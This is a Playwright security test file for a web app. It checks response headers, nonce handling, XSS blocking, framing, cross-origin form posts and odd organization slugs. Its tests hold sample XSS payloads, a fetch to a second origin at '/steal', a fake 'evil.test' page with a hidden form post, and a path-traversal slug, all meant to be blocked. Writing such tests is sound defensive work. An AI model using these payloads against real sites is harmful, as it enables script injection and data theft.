import { expect } from "@playwright/test";
import { blocked, createOrganization, newPerson, test, unique } from "./helpers";

const WEB = "http://localhost:3100";
const ELSEWHERE = "http://localhost:8110"; // another origin that really answers

test("every answer carries the security headers", async ({ request }) => {
  for (const path of ["/login", "/no-such-page", "/api/v1/health/live", "/api/v1/orgs"]) {
    const headers = (await request.get(path)).headers();
    expect(headers["x-content-type-options"], path).toBe("nosniff");
    expect(headers["x-frame-options"], path).toBe("DENY");
    expect(headers["referrer-policy"], path).toBe("same-origin");
    expect(headers["strict-transport-security"], path).toContain("max-age=31536000");
    expect(headers["x-powered-by"], path).toBeUndefined();
  }
  const nonceOf = (policy: string) => policy.match(/'nonce-([^']+)'/)?.[1];
  const mine = { headers: { "x-nonce": "chosen", "content-security-policy": "script-src *" } };
  const first = await request.get("/login", mine);
  const second = await request.get("/login", mine);
  const nonce = nonceOf(first.headers()["content-security-policy"]);
  expect(nonce).toBeTruthy();
  expect(nonce).not.toBe("chosen");
  expect(nonce).not.toBe(nonceOf(second.headers()["content-security-policy"]));
  expect(await first.text()).toContain(`nonce="${nonce}"`);
  expect(await first.text()).not.toContain("chosen");
});

test("a script that gets into a page can't run or send anything", async ({ browser }) => {
  const { page } = await newPerson(browser);
  await createOrganization(page, unique("xss"));
  const sent: string[] = [];
  // Blocked requests are announced too, but only one that really left can finish.
  page.on("requestfinished", (request) => {
    if (!request.url().startsWith(WEB)) sent.push(request.url());
  });
  const result = await page.evaluate(async (elsewhere) => {
    const ran: string[] = [];
    Object.assign(window, { ran });
    document.body.insertAdjacentHTML(
      "beforeend",
      `<img src="data:," onerror="ran.push('handler')"><img src="${elsewhere}/steal">` +
        `<iframe srcdoc="<script>parent.ran.push('frame')</` + `script>"></iframe>`,
    );
    const inline = document.createElement("div");
    inline.innerHTML = "<a href=\"javascript:ran.push('link')\">x</a>";
    document.body.append(inline);
    inline.querySelector("a")!.click();
    const outcome = await fetch(`${elsewhere}/steal`).then(
      () => "sent",
      () => "blocked",
    );
    await new Promise((resolve) => setTimeout(resolve, 500));
    return { ran, outcome, cookies: document.cookie };
  }, ELSEWHERE);
  expect(result).toEqual({ ran: [], outcome: "blocked", cookies: "" });
  expect(sent).toEqual([]);
  expect(blocked.length).toBeGreaterThanOrEqual(4);
  blocked.length = 0; // these were meant to be blocked
});

test("another site can't embed the app or act for someone", async ({ browser }) => {
  const { page } = await newPerson(browser);
  await page.route("http://evil.test/**", (route) =>
    route.fulfill({
      contentType: "text/html",
      body:
        `<iframe src="${WEB}/login"></iframe>` +
        `<form method="post" enctype="text/plain" action="${WEB}/api/v1/orgs"><button>Win</button></form>`,
    }),
  );
  await page.goto("http://evil.test/");
  await expect.poll(() => page.frames().length).toBe(2);
  await expect(page.frameLocator("iframe").getByLabel("Email")).toHaveCount(0);
  const [answer] = await Promise.all([
    page.waitForResponse(`${WEB}/api/v1/orgs`),
    page.getByRole("button", { name: "Win" }).click(),
  ]);
  expect(answer.status()).toBe(403);
  expect((await answer.json()).error.code).toBe("origin_not_allowed");
  blocked.length = 0;
});

test("made-up organization addresses all look the same", async ({ browser }) => {
  const { page } = await newPerson(browser);
  for (const slug of ["no-such-org", "www", "admin", "A_B", "%2e%2e%2fauth", "x".repeat(60)]) {
    await page.goto(`/org/${slug}/documents`);
    await expect(page.getByText(/not found|could not be found/i).first(), slug).toBeVisible();
  }
});
